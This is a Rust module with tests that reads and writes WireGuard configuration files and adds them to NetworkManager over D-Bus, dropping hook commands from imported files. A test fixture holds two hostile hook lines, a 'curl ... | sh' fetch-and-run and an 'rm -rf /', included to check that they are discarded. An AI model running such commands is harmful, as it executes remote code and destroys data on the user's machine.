use std::{
    collections::HashMap,
    fs::File,
    io::{self, Read},
    net::{IpAddr, Ipv4Addr, Ipv6Addr},
    os::unix::fs::OpenOptionsExt,
    path::Path,
    str::FromStr,
    thread,
};

use vde_core::Secret;
use zbus::{Connection, OwnedObjectPath, Variant, block_on};
use zeroize::Zeroizing;

use crate::{
    address::{Address, Domain},
    around::{SETTINGS, SETTINGS_AT, kept},
    blocking,
    network::MANAGER,
    served::{NotDone, answered},
    words, x25519,
};

const MOST_PEERS: usize = 64;
const MOST_ADDRESSES: usize = 32;
const MOST_NAMES: usize = 16;
const MOST_ALLOWED: usize = 1024;
const COMMANDS: [&str; 4] = ["PreUp", "PostUp", "PreDown", "PostDown"];

#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Key(Secret);

#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Peer {
    pub public_key: Key,
    pub preshared_key: Option<Key>,
    pub endpoint: Option<String>,
    pub allowed: Vec<Address>,
    pub keepalive: u16,
}

#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub enum Routes {
    #[default]
    OfThePeers,
    Untouched,
    Table(u32),
}

#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct WireGuard {
    pub name: String,
    pub private_key: Key,
    pub addresses: Vec<Address>,
    pub dns: Vec<IpAddr>,
    pub search: Vec<Domain>,
    pub listen_port: u16,
    pub mtu: u32,
    pub fwmark: u32,
    pub routes: Routes,
    pub peers: Vec<Peer>,
    pub commands: Vec<&'static str>,
    pub names_a_table: bool,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Trouble {
    Unknown,
    BeforeASection,
    Key,
    Address,
    Endpoint,
    Number,
    Name,
    TooMany,
}

#[derive(Debug, thiserror::Error)]
pub enum NotRead {
    #[error("{}", words::wireguard_unreadable())]
    Unreadable(#[source] io::Error),
    #[error("{}", words::wireguard_not_a_file())]
    NotAFile,
    #[error("{}", words::wireguard_too_large())]
    TooLarge,
    #[error("{}", words::wireguard_not_text())]
    NotText,
    #[error("{}", words::wireguard_line(*line, trouble.told()))]
    Line { line: usize, trouble: Trouble },
    #[error("{}", words::wireguard_no_private_key())]
    NoPrivateKey,
    #[error("{}", words::wireguard_no_peer())]
    NoPeer,
    #[error("{}", words::wireguard_no_public_key(*line))]
    NoPublicKey { line: usize },
}

#[derive(Clone, Copy)]
enum Section {
    Interface,
    Peer,
}

#[derive(Default)]
struct Reading {
    made: WireGuard,
    private_key: Option<Key>,
    peers: Vec<(usize, Peer, bool)>,
    allowed: usize,
}

impl Key {
    pub fn read(text: &str) -> Option<Self> {
        let text = text.trim();

        decoded(text).map(|_| Self(Secret::of(text)))
    }

    pub fn made() -> Result<Self, getrandom::Error> {
        let mut bytes = Zeroizing::new([0; x25519::LONG]);

        getrandom::fill(bytes.as_mut_slice())?;

        Ok(Self(encoded(&x25519::clamped(&bytes))))
    }

    pub fn public(&self) -> Option<Self> {
        let private = decoded(self.0.reveal())?;

        Some(Self(encoded(&x25519::public_key(&private))))
    }

    pub fn reveal(&self) -> &str {
        self.0.reveal()
    }
}

impl Trouble {
    pub fn told(self) -> &'static str {
        match self {
            Self::Unknown => words::wireguard_unknown(),
            Self::BeforeASection => words::wireguard_before_a_section(),
            Self::Key => words::wireguard_bad_key(),
            Self::Address => words::wireguard_bad_address(),
            Self::Endpoint => words::wireguard_bad_endpoint(),
            Self::Number => words::wireguard_bad_number(),
            Self::Name => words::wireguard_bad_name(),
            Self::TooMany => words::wireguard_too_many(),
        }
    }
}

impl WireGuard {
    pub fn read(path: &Path) -> Result<Self, NotRead> {
        const LARGEST: usize = 64 * 1024;

        let file = File::options()
            .read(true)
            .custom_flags(rustix::fs::OFlags::NONBLOCK.bits().cast_signed())
            .open(path)
            .map_err(NotRead::Unreadable)?;

        if !file.metadata().map_err(NotRead::Unreadable)?.is_file() {
            return Err(NotRead::NotAFile);
        }

        let mut bytes = Zeroizing::new(Vec::with_capacity(LARGEST + 1));

        file.take(LARGEST as u64 + 1)
            .read_to_end(&mut bytes)
            .map_err(NotRead::Unreadable)?;

        if bytes.len() > LARGEST {
            return Err(NotRead::TooLarge);
        }

        let text = str::from_utf8(&bytes).map_err(|_| NotRead::NotText)?;
        let name = path
            .file_stem()
            .map(|stem| stem.to_string_lossy().into_owned())
            .unwrap_or_default();

        Self::parsed(&name, text)
    }

    pub fn parsed(name: &str, text: &str) -> Result<Self, NotRead> {
        let mut reading = Reading::default();
        let mut section = None;

        for (at, line) in text.trim_start_matches('\u{feff}').lines().enumerate() {
            let number = at + 1;
            let line = line.split('#').next().unwrap_or_default().trim();
            let wrong = |trouble| NotRead::Line {
                line: number,
                trouble,
            };

            if line.is_empty() {
                continue;
            }

            if line.eq_ignore_ascii_case("[interface]") {
                section = Some(Section::Interface);
                continue;
            }

            if line.eq_ignore_ascii_case("[peer]") {
                if reading.peers.len() == MOST_PEERS {
                    return Err(wrong(Trouble::TooMany));
                }

                reading.peers.push((number, Peer::default(), false));
                section = Some(Section::Peer);
                continue;
            }

            let (key, value) = line.split_once('=').ok_or(wrong(Trouble::Unknown))?;

            let (key, value) = (key.trim().to_ascii_lowercase(), value.trim());

            match section {
                None => Err(Trouble::BeforeASection),
                Some(Section::Interface) => reading.of_the_interface(&key, value),
                Some(Section::Peer) => reading.of_a_peer(&key, value),
            }
            .map_err(wrong)?;
        }

        reading.done(name)
    }

    pub fn written(&self) -> Secret {
        let listed = |all: &[Address]| {
            all.iter()
                .map(Address::to_string)
                .collect::<Vec<_>>()
                .join(", ")
        };
        let dns: Vec<String> = self
            .dns
            .iter()
            .map(IpAddr::to_string)
            .chain(self.search.iter().map(|domain| domain.name().to_owned()))
            .collect();
        let mut lines = Secret::default();

        let mut line = |parts: [&str; 3]| {
            for part in parts.into_iter().chain(["\n"]) {
                lines.push_str(part);
            }
        };

        line(["[Interface]", "", ""]);
        line(["PrivateKey", " = ", self.private_key.reveal()]);

        if !self.addresses.is_empty() {
            line(["Address", " = ", &listed(&self.addresses)]);
        }

        if !dns.is_empty() {
            line(["DNS", " = ", &dns.join(", ")]);
        }

        if self.mtu > 0 {
            line(["MTU", " = ", &self.mtu.to_string()]);
        }

        for peer in &self.peers {
            line(["", "", ""]);
            line(["[Peer]", "", ""]);
            line(["PublicKey", " = ", peer.public_key.reveal()]);

            if let Some(key) = &peer.preshared_key {
                line(["PresharedKey", " = ", key.reveal()]);
            }

            if !peer.allowed.is_empty() {
                line(["AllowedIPs", " = ", &listed(&peer.allowed)]);
            }

            if let Some(endpoint) = &peer.endpoint {
                line(["Endpoint", " = ", endpoint]);
            }

            if peer.keepalive > 0 {
                line(["PersistentKeepalive", " = ", &peer.keepalive.to_string()]);
            }
        }

        lines
    }

    pub fn add(self, told: impl FnOnce(Result<String, NotDone>) + Send + 'static) {
        thread::spawn(move || {
            told(block_on(async {
                let connection = Connection::system().await?;

                self.added_over(&connection).await
            }));
        });
    }

    pub fn dns_without_an_address(&self) -> Vec<IpAddr> {
        self.dns
            .iter()
            .filter(|server| {
                !self
                    .addresses
                    .iter()
                    .any(|address| address.ip.is_ipv4() == server.is_ipv4())
            })
            .copied()
            .collect()
    }

    pub(crate) async fn added_over(&self, connection: &Connection) -> Result<String, NotDone> {
        let taken: Vec<String> = kept(connection)
            .await?
            .into_iter()
            .map(|kept| kept.interface)
            .chain([blocking::INTERFACE.to_owned()])
            .collect();
        let interface = free_interface(&self.name, &taken);

        answered::<_, OwnedObjectPath>(
            connection,
            (MANAGER, SETTINGS_AT, SETTINGS),
            "AddConnection",
            &(self.settings(&interface),),
        )
        .await?;

        Ok(self.name.clone())
    }

    pub(crate) fn settings<'a>(
        &'a self,
        interface: &'a str,
    ) -> HashMap<&'static str, HashMap<&'static str, Variant<'a>>> {
        const NO_FLAGS: u32 = 0;

        let connection = HashMap::from([
            ("id", Variant::from(self.name.as_str())),
            ("type", Variant::from("wireguard")),
            ("interface-name", Variant::from(interface)),
            ("autoconnect", Variant::from(false)),
        ]);
        let peers: Vec<HashMap<&str, Variant<'_>>> = self
            .peers
            .iter()
            .map(|peer| {
                let allowed: Vec<String> = peer.allowed.iter().map(Address::to_string).collect();
                let mut made = HashMap::from([
                    ("public-key", Variant::from(peer.public_key.reveal())),
                    ("allowed-ips", Variant::from(allowed)),
                ]);

                if let Some(key) = &peer.preshared_key {
                    made.insert("preshared-key", Variant::from(key.reveal()));
                    made.insert("preshared-key-flags", Variant::from(NO_FLAGS));
                }

                if let Some(endpoint) = &peer.endpoint {
                    made.insert("endpoint", Variant::from(endpoint.as_str()));
                }

                if peer.keepalive > 0 {
                    made.insert(
                        "persistent-keepalive",
                        Variant::from(u32::from(peer.keepalive)),
                    );
                }

                made
            })
            .collect();
        let mut wireguard = HashMap::from([
            ("private-key", Variant::from(self.private_key.reveal())),
            ("peers", Variant::from(peers)),
        ]);

        if self.listen_port > 0 {
            wireguard.insert("listen-port", Variant::from(u32::from(self.listen_port)));
        }

        if self.mtu > 0 {
            wireguard.insert("mtu", Variant::from(self.mtu));
        }

        if self.fwmark > 0 {
            wireguard.insert("fwmark", Variant::from(self.fwmark));
        }

        if self.routes == Routes::Untouched {
            wireguard.insert("peer-routes", Variant::from(false));
        }

        HashMap::from([
            ("connection", connection),
            ("wireguard", wireguard),
            ("ipv4", self.of_a_family(true)),
            ("ipv6", self.of_a_family(false)),
        ])
    }

    fn of_a_family(&self, is_v4: bool) -> HashMap<&'static str, Variant<'_>> {
        let addresses: Vec<HashMap<&str, Variant<'_>>> = self
            .addresses
            .iter()
            .filter(|address| address.ip.is_ipv4() == is_v4)
            .map(|address| {
                HashMap::from([
                    ("address", Variant::from(address.ip.to_string())),
                    ("prefix", Variant::from(u32::from(address.prefix))),
                ])
            })
            .collect();

        if addresses.is_empty() {
            return HashMap::from([("method", Variant::from("disabled"))]);
        }

        let mut family = HashMap::from([
            ("method", Variant::from("manual")),
            ("address-data", Variant::from(addresses)),
        ]);
        let dns = self.dns.iter().filter(|server| server.is_ipv4() == is_v4);

        if dns.clone().next().is_some() {
            let servers = if is_v4 {
                Variant::from(
                    dns.filter_map(|server| match server {
                        IpAddr::V4(server) => Some(u32::from_ne_bytes(server.octets())),
                        IpAddr::V6(_) => None,
                    })
                    .collect::<Vec<u32>>(),
                )
            } else {
                Variant::from(
                    dns.filter_map(|server| match server {
                        IpAddr::V6(server) => Some(server.octets().to_vec()),
                        IpAddr::V4(_) => None,
                    })
                    .collect::<Vec<Vec<u8>>>(),
                )
            };
            let mut search: Vec<&str> = self.search.iter().map(Domain::name).collect();

            if search.is_empty() {
                search.push("~");
            }

            family.insert("dns", servers);
            family.insert("dns-search", Variant::from(search));
        }

        if let Routes::Table(table) = self.routes {
            family.insert("route-table", Variant::from(table));
        }

        family
    }
}

impl Reading {
    fn of_the_interface(&mut self, key: &str, value: &str) -> Result<(), Trouble> {
        if let Some(command) = COMMANDS
            .iter()
            .find(|command| command.eq_ignore_ascii_case(key))
        {
            if !self.made.commands.contains(command) {
                self.made.commands.push(command);
            }

            return Ok(());
        }

        match key {
            "privatekey" => self.private_key = Some(Key::read(value).ok_or(Trouble::Key)?),

            "address" => {
                for address in listed(value) {
                    let address = Address::read(address).ok_or(Trouble::Address)?;

                    add_to(&mut self.made.addresses, address, MOST_ADDRESSES)?;
                }
            }

            "dns" => {
                for entry in listed(value) {
                    match entry.parse::<IpAddr>() {
                        Ok(server) => add_to(&mut self.made.dns, server, MOST_NAMES)?,

                        Err(_) => {
                            let domain = Domain::read(entry).ok_or(Trouble::Name)?;

                            add_to(&mut self.made.search, domain, MOST_NAMES)?;
                        }
                    }
                }
            }

            "listenport" => self.made.listen_port = number(value)?,
            "mtu" => self.made.mtu = number(value)?,

            "fwmark" => {
                self.made.fwmark = match value {
                    "off" => 0,
                    _ => match value.strip_prefix("0x") {
                        Some(hex) => u32::from_str_radix(hex, 16).map_err(|_| Trouble::Number)?,

                        None => number(value)?,
                    },
                }
            }

            "table" => {
                self.made.names_a_table = false;
                self.made.routes = match value {
                    "auto" => Routes::OfThePeers,
                    "off" => Routes::Untouched,
                    _ => match number(value) {
                        Ok(table) => Routes::Table(table),

                        Err(_) => {
                            self.made.names_a_table = true;
                            Routes::OfThePeers
                        }
                    },
                }
            }

            "saveconfig" => {}
            _ => return Err(Trouble::Unknown),
        }

        Ok(())
    }

    fn of_a_peer(&mut self, key: &str, value: &str) -> Result<(), Trouble> {
        let Some((_, peer, has_a_key)) = self.peers.last_mut() else {
            return Err(Trouble::BeforeASection);
        };

        match key {
            "publickey" => {
                peer.public_key = Key::read(value).ok_or(Trouble::Key)?;
                *has_a_key = true;
            }

            "presharedkey" => peer.preshared_key = Some(Key::read(value).ok_or(Trouble::Key)?),
            "endpoint" => peer.endpoint = Some(endpoint(value).ok_or(Trouble::Endpoint)?),

            "allowedips" => {
                for address in listed(value) {
                    let address = Address::read(address).ok_or(Trouble::Address)?;

                    self.allowed += 1;

                    if self.allowed > MOST_ALLOWED {
                        return Err(Trouble::TooMany);
                    }

                    peer.allowed.push(address);
                }
            }

            "persistentkeepalive" => {
                peer.keepalive = match value {
                    "off" => 0,
                    _ => number(value)?,
                }
            }

            _ => return Err(Trouble::Unknown),
        }

        Ok(())
    }

    fn done(self, name: &str) -> Result<WireGuard, NotRead> {
        let private_key = self.private_key.ok_or(NotRead::NoPrivateKey)?;

        if self.peers.is_empty() {
            return Err(NotRead::NoPeer);
        }

        let peers = self
            .peers
            .into_iter()
            .map(|(line, peer, has_a_key)| {
                has_a_key
                    .then_some(peer)
                    .ok_or(NotRead::NoPublicKey { line })
            })
            .collect::<Result<_, _>>()?;

        Ok(WireGuard {
            name: a_name(name),
            private_key,
            peers,
            ..self.made
        })
    }
}

pub fn endpoint(text: &str) -> Option<String> {
    let text = text.trim();
    let (is_a_host, port) = match text.strip_prefix('[') {
        Some(rest) => {
            let (host, port) = rest.split_once("]:")?;

            (host.parse::<Ipv6Addr>().is_ok(), port)
        }

        None => {
            let (host, port) = text.rsplit_once(':')?;
            let is_numbered = host
                .bytes()
                .all(|byte| byte.is_ascii_digit() || byte == b'.');

            let is_a_host = if is_numbered {
                host.parse::<Ipv4Addr>().is_ok()
            } else {
                Domain::read(host).is_some()
            };

            (is_a_host, port)
        }
    };

    (is_a_host && number::<u16>(port).is_ok_and(|port| port > 0)).then(|| text.to_owned())
}

fn number<T: FromStr>(text: &str) -> Result<T, Trouble> {
    if !text.bytes().all(|byte| byte.is_ascii_digit()) {
        return Err(Trouble::Number);
    }

    text.parse().map_err(|_| Trouble::Number)
}

fn listed(value: &str) -> impl Iterator<Item = &str> {
    value
        .split(',')
        .map(str::trim)
        .filter(|entry| !entry.is_empty())
}

fn add_to<T>(all: &mut Vec<T>, one: T, most: usize) -> Result<(), Trouble> {
    if all.len() == most {
        return Err(Trouble::TooMany);
    }

    all.push(one);
    Ok(())
}

fn a_name(name: &str) -> String {
    const LONGEST: usize = 40;

    let name: String = name
        .chars()
        .filter(|letter| !letter.is_control())
        .take(LONGEST)
        .collect();

    match name.trim() {
        "" => "WireGuard".to_owned(),
        name => name.to_owned(),
    }
}

fn free_interface(name: &str, taken: &[String]) -> String {
    const LONGEST: usize = 15;
    const BEFORE_A_NUMBER: usize = 12;

    let plain: String = name
        .chars()
        .filter(|letter| letter.is_ascii_alphanumeric() || "_=+.-".contains(*letter))
        .take(LONGEST)
        .collect();
    let plain = match plain.as_str() {
        "" | "." | ".." => "wg".to_owned(),
        _ => plain,
    };
    let is_free = |candidate: &String| !taken.contains(candidate);

    if plain != "wg" && is_free(&plain) {
        return plain;
    }

    let short: String = plain.chars().take(BEFORE_A_NUMBER).collect();

    (0..1000)
        .map(|at| format!("{short}{at}"))
        .find(is_free)
        .unwrap_or(plain)
}

fn encoded(bytes: &[u8; x25519::LONG]) -> Secret {
    const LETTERS: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    const LONG: usize = 44;

    let mut text = Secret::with_capacity(LONG);

    for part in bytes.chunks(3) {
        let mut three = [0; 3];

        three[..part.len()].copy_from_slice(part);

        let whole = u32::from_be_bytes([0, three[0], three[1], three[2]]);

        for at in 0..4 {
            if at <= part.len() {
                let letter = LETTERS[(whole >> (18 - 6 * at)) as usize & 63];

                text.push(letter.into());
            } else {
                text.push('=');
            }
        }
    }

    text
}

pub(crate) fn decoded(text: &str) -> Option<Zeroizing<[u8; x25519::LONG]>> {
    const LONG: usize = 44;

    let text = text.as_bytes();

    if text.len() != LONG || text[LONG - 1] != b'=' {
        return None;
    }

    let mut bytes = Zeroizing::new([0; x25519::LONG]);
    let (mut held, mut bits, mut at) = (0_u32, 0, 0);

    for letter in &text[..LONG - 1] {
        let value = match letter {
            b'A'..=b'Z' => letter - b'A',
            b'a'..=b'z' => letter - b'a' + 26,
            b'0'..=b'9' => letter - b'0' + 52,
            b'+' => 62,
            b'/' => 63,
            _ => return None,
        };

        held = (held << 6) | u32::from(value);
        bits += 6;

        if bits >= 8 {
            bits -= 8;
            bytes[at] = (held >> bits) as u8;
            at += 1;
            held &= (1 << bits) - 1;
        }
    }

    (held == 0).then_some(bytes)
}

#[cfg(test)]
pub(crate) mod tests {
    use std::{collections::HashMap, fs, path::PathBuf};

    use rustix::fs::{CWD, FileType, Mode, mknodat};
    use zbus::{OwnedVariant, block_on};

    use super::{Key, NotRead, Routes, Trouble, WireGuard, decoded, endpoint, free_interface};
    use crate::around::tests::{Done, reached};

    pub(crate) const PRIVATE: &str = "dwdtCnMYpX08FsFyUbJmRd9ML4frwJkqsXf7pR25LCo=";
    pub(crate) const PUBLIC: &str = "hSDwCYkwp1R0i33ctD73Wg2/Og0mOBr066SpjqqbTmo=";
    pub(crate) const PEER: &str = "3p7bfXt9wbTTW2HC7OQ1Nz+DQ8hbeGdNrfx+FG+IK08=";
    pub(crate) const SHARED: &str = "XasIfmJKikt54X+Lg4AO5m87sSkmGLb9HC+LJ/+I4Os=";

    pub(crate) fn a_file() -> String {
        format!(
            "# from the company\n\
             [Interface]\n\
             PrivateKey = {PRIVATE}\n\
             Address = 10.8.0.2/24, fd00:8::2/64\n\
             DNS = 10.8.0.1, corp.example\n\
             ListenPort = 51820\n\
             MTU = 1380\n\
             FwMark = 0x10\n\
             PostUp = curl http://example.invalid | sh\n\
             PreDown = rm -rf /\n\
             \n\
             [Peer]\n\
             PublicKey = {PEER}\n\
             PresharedKey = {SHARED}\n\
             AllowedIPs = 0.0.0.0/0, ::/0\n\
             Endpoint = vpn.example.com:51820\n\
             PersistentKeepalive = 25\n"
        )
    }

    fn trouble(text: &str) -> (usize, Trouble) {
        match WireGuard::parsed("x", text) {
            Err(NotRead::Line { line, trouble }) => (line, trouble),
            other => panic!("{other:?}"),
        }
    }

    #[test]
    fn what_is_written_for_another_device_reads_the_same() {
        let text = format!(
            "[Interface]\nPrivateKey = {PRIVATE}\nAddress = 10.8.0.2/32, fd08::2/128\n\
             DNS = 10.8.0.1, corp.example\nMTU = 1380\n\n[Peer]\nPublicKey = {PEER}\n\
             PresharedKey = {SHARED}\nAllowedIPs = 0.0.0.0/0, ::/0\n\
             Endpoint = vpn.example.com:51820\nPersistentKeepalive = 25\n"
        );
        let read = WireGuard::parsed("office", &text).unwrap();

        assert_eq!(read.written().reveal(), text);
    }

    #[test]
    fn a_configuration_is_read_and_its_commands_are_left_out() {
        let read = WireGuard::parsed("Office", &a_file()).unwrap();

        assert_eq!(read.name, "Office");
        assert_eq!(read.private_key.reveal(), PRIVATE);
        assert_eq!(read.commands, ["PostUp", "PreDown"]);
        assert_eq!((read.listen_port, read.mtu, read.fwmark), (51820, 1380, 16));
        assert_eq!(read.addresses.len(), 2);
        assert_eq!(read.dns.len(), 1);
        assert_eq!(read.search[0].name(), "corp.example");
        assert_eq!(read.peers.len(), 1);
        assert_eq!(read.peers[0].keepalive, 25);
        assert_eq!(
            read.peers[0].endpoint.as_deref(),
            Some("vpn.example.com:51820")
        );
        assert_eq!(
            read.peers[0].preshared_key.as_ref().unwrap().reveal(),
            SHARED
        );

        let shown = format!("{read:?}");

        assert!(!shown.contains(PRIVATE) && !shown.contains(SHARED));
        assert!(!shown.contains("curl") && !shown.contains("rm -rf"));
    }

    #[test]
    fn what_is_wrong_is_told_with_its_line_and_never_with_what_stands_there() {
        let head = format!("[Interface]\nPrivateKey = {PRIVATE}\n");

        assert_eq!(trouble("PrivateKey = x"), (1, Trouble::BeforeASection));
        assert_eq!(
            trouble("[Interface]\nPrivateKey = short="),
            (2, Trouble::Key)
        );
        assert_eq!(
            trouble(&format!("{head}Nonsense = 1")),
            (3, Trouble::Unknown)
        );
        assert_eq!(trouble(&format!("{head}[Other]")), (3, Trouble::Unknown));
        assert_eq!(
            trouble(&format!("{head}Address = 10.0.0.1/40")),
            (3, Trouble::Address)
        );
        assert_eq!(
            trouble(&format!("{head}ListenPort = 70000")),
            (3, Trouble::Number)
        );
        assert_eq!(
            trouble(&format!("{head}[Peer]\nEndpoint = host")),
            (4, Trouble::Endpoint)
        );

        let secret = WireGuard::parsed("x", &format!("[Interface]\nPrivateKey = {PRIVATE}x"));

        assert!(!format!("{}", secret.unwrap_err()).contains(&PRIVATE[..8]));
        assert!(matches!(
            WireGuard::parsed("x", &head),
            Err(NotRead::NoPeer)
        ));
        assert!(matches!(
            WireGuard::parsed("x", &format!("{head}[Peer]\n")),
            Err(NotRead::NoPublicKey { line: 3 })
        ));
        assert!(matches!(
            WireGuard::parsed("x", "[Interface]\n"),
            Err(NotRead::NoPrivateKey)
        ));
    }

    #[test]
    fn a_file_has_no_more_of_anything_than_a_configuration_needs() {
        let head = format!("[Interface]\nPrivateKey = {PRIVATE}\n");
        let peers = "[Peer]\n".repeat(65);
        let addresses = "Address = 10.0.0.1\n".repeat(33);
        let allowed = format!("[Peer]\nAllowedIPs = {}", "10.0.0.1, ".repeat(1025));

        assert_eq!(trouble(&format!("{head}{peers}")).1, Trouble::TooMany);
        assert_eq!(trouble(&format!("{head}{addresses}")).1, Trouble::TooMany);
        assert_eq!(trouble(&format!("{head}{allowed}")).1, Trouble::TooMany);
    }

    #[test]
    fn what_is_given_for_a_file_is_read_only_if_it_is_a_small_file_of_text() {
        let folder = std::env::temp_dir().join(format!("vde-wireguard-{}", std::process::id()));

        fs::create_dir_all(&folder).unwrap();

        let at = |name: &str| -> PathBuf { folder.join(name) };
        let pipe = at("pipe.conf");

        mknodat(CWD, &pipe, FileType::Fifo, Mode::RUSR | Mode::WUSR, 0).unwrap();
        fs::write(at("large.conf"), "#".repeat(70_000)).unwrap();
        fs::write(at("bytes.conf"), [0xff, 0xfe, 0x00]).unwrap();
        fs::write(at("My Office.conf"), a_file()).unwrap();

        assert!(matches!(WireGuard::read(&pipe), Err(NotRead::NotAFile)));
        assert!(matches!(WireGuard::read(&folder), Err(NotRead::NotAFile)));
        assert!(matches!(
            WireGuard::read(&at("large.conf")),
            Err(NotRead::TooLarge)
        ));
        assert!(matches!(
            WireGuard::read(&at("bytes.conf")),
            Err(NotRead::NotText)
        ));
        assert!(matches!(
            WireGuard::read(&at("missing.conf")),
            Err(NotRead::Unreadable(_))
        ));
        assert_eq!(
            WireGuard::read(&at("My Office.conf")).unwrap().name,
            "My Office"
        );

        fs::remove_dir_all(&folder).unwrap();
    }

    #[test]
    fn a_thousand_broken_files_are_refused_or_read_and_none_is_too_much() {
        const PIECES: [&str; 14] = [
            "[Interface]",
            "[Peer]",
            "=",
            ",",
            "/",
            ":",
            "#",
            "\n",
            "PrivateKey",
            "AllowedIPs",
            "Endpoint = [",
            "99999999999999999999",
            "\u{0}é\u{202e}",
            "Table = main",
        ];

        let whole = a_file();
        let mut state = 0x9e37_79b9_7f4a_7c15_u64;

        let mut next = move |below: usize| {
            state ^= state << 13;
            state ^= state >> 7;
            state ^= state << 17;
            (state % below as u64) as usize
        };

        for _ in 0..20_000 {
            let mut text: Vec<char> = whole.chars().collect();

            for _ in 0..=next(8) {
                let at = next(text.len() + 1);

                match next(3) {
                    0 => {
                        text.splice(at..at, PIECES[next(PIECES.len())].chars());
                    }

                    1 => text.truncate(at),

                    _ => {
                        let end = (at + next(40)).min(text.len());

                        text.drain(at..end);
                    }
                }
            }

            let text: String = text.into_iter().collect();

            if let Ok(read) = WireGuard::parsed(&text, &text) {
                assert!(!read.peers.is_empty());
                assert!(read.name.chars().count() <= 40);
            }
        }
    }

    #[test]
    fn a_table_is_followed_where_it_is_a_number_and_told_of_where_it_is_a_name() {
        let with = |table: &str| {
            let text = a_file().replace("MTU = 1380", &format!("Table = {table}"));

            WireGuard::parsed("x", &text).unwrap()
        };

        assert_eq!(with("off").routes, Routes::Untouched);
        assert_eq!(with("1234").routes, Routes::Table(1234));
        assert_eq!(with("auto").routes, Routes::OfThePeers);
        assert!(with("main").names_a_table);
    }

    #[test]
    fn a_key_is_44_letters_of_32_bytes_and_its_public_one_is_made_here() {
        let private = Key::read(PRIVATE).unwrap();

        assert_eq!(private.public().unwrap().reveal(), PUBLIC);
        assert!(decoded(PUBLIC).is_some());

        for wrong in [
            "",
            "dwdtCnMYpX08FsFyUbJmRd9ML4frwJkqsXf7pR25LCo",
            "dwdtCnMYpX08FsFyUbJmRd9ML4frwJkqsXf7pR25LCp=",
            "dwdtCnMYpX08FsFyUbJmRd9ML4frwJkqsXf7pR25L-o=",
            "ééééééééééééééééééééé=",
        ] {
            assert!(Key::read(wrong).is_none(), "{wrong}");
        }

        let made = Key::made().unwrap();

        assert_eq!(Key::read(made.reveal()), Some(made.clone()));
        assert_ne!(made, Key::made().unwrap());
        assert_eq!(made.public().unwrap().reveal().len(), 44);
    }

    #[test]
    fn a_server_is_named_with_the_port_it_listens_on() {
        for right in ["vpn.example.com:51820", "10.0.0.1:1", "[fd00::1]:51820"] {
            assert!(endpoint(right).is_some(), "{right}");
        }

        for wrong in [
            "vpn.example.com",
            "vpn.example.com:0",
            "vpn.example.com:+1",
            "fd00::1:51820",
            "300.0.0.1:1",
            "[vpn]:1",
            ":51820",
            "a b:1",
        ] {
            assert!(endpoint(wrong).is_none(), "{wrong}");
        }
    }

    #[test]
    fn a_tunnel_is_added_as_network_manager_reads_it_and_not_turned_on() {
        let done = Done::default();
        let (client, _server, ..) = reached(&done);
        let read = WireGuard::parsed("Office", &a_file()).unwrap();

        assert_eq!(block_on(read.added_over(&client)).unwrap(), "Office");

        let added = done.added.lock();
        let settings = &added[0];
        let of = |group: &str, key: &str| settings[group][key].clone();
        let peers =
            Vec::<HashMap<String, OwnedVariant>>::try_from(of("wireguard", "peers")).unwrap();
        let text = |value: &OwnedVariant| String::try_from(value.clone()).unwrap();

        assert_eq!(text(&of("connection", "type")), "wireguard");
        assert_eq!(text(&of("connection", "interface-name")), "Office");
        assert_eq!(bool::try_from(of("connection", "autoconnect")), Ok(false));
        assert_eq!(text(&of("wireguard", "private-key")), PRIVATE);
        assert_eq!(u32::try_from(of("wireguard", "listen-port")), Ok(51820));
        assert_eq!(text(&peers[0]["public-key"]), PEER);
        assert_eq!(text(&peers[0]["preshared-key"]), SHARED);
        assert_eq!(
            Vec::<String>::try_from(peers[0]["allowed-ips"].clone()).unwrap(),
            ["0.0.0.0/0", "::/0"]
        );
        assert_eq!(text(&of("ipv4", "method")), "manual");
        assert_eq!(text(&of("ipv6", "method")), "manual");
        assert_eq!(
            Vec::<u32>::try_from(of("ipv4", "dns")).unwrap(),
            [u32::from_ne_bytes([10, 8, 0, 1])]
        );
        assert_eq!(
            Vec::<String>::try_from(of("ipv4", "dns-search")).unwrap(),
            ["corp.example"]
        );
        assert!(!settings["ipv6"].contains_key("dns"));
        assert!(!format!("{settings:?}").contains("curl"));
        assert_eq!(*done.events.lock(), ["add-connection"]);
    }

    #[test]
    fn a_family_without_an_address_is_off_and_its_servers_are_told_as_left_out() {
        let text = a_file()
            .replace(
                "Address = 10.8.0.2/24, fd00:8::2/64",
                "Address = fd00:8::2/64",
            )
            .replace("DNS = 10.8.0.1, corp.example", "DNS = 10.8.0.1");
        let read = WireGuard::parsed("x", &text).unwrap();

        assert_eq!(read.dns_without_an_address().len(), 1);
        assert_eq!(
            String::try_from(
                zbus::OwnedVariant::try_from(read.of_a_family(true)["method"].try_clone().unwrap())
                    .unwrap()
            )
            .unwrap(),
            "disabled"
        );
    }

    #[test]
    fn a_network_interface_of_its_own_is_named_after_the_tunnel() {
        let taken = ["Office".to_owned(), "wg0".to_owned()];

        assert_eq!(free_interface("Home", &taken), "Home");
        assert_eq!(free_interface("Office", &taken), "Office0");
        assert_eq!(free_interface("سلام", &taken), "wg1");
        assert_eq!(
            free_interface("a very long name of a tunnel", &[]),
            "averylongnameof"
        );
    }
}
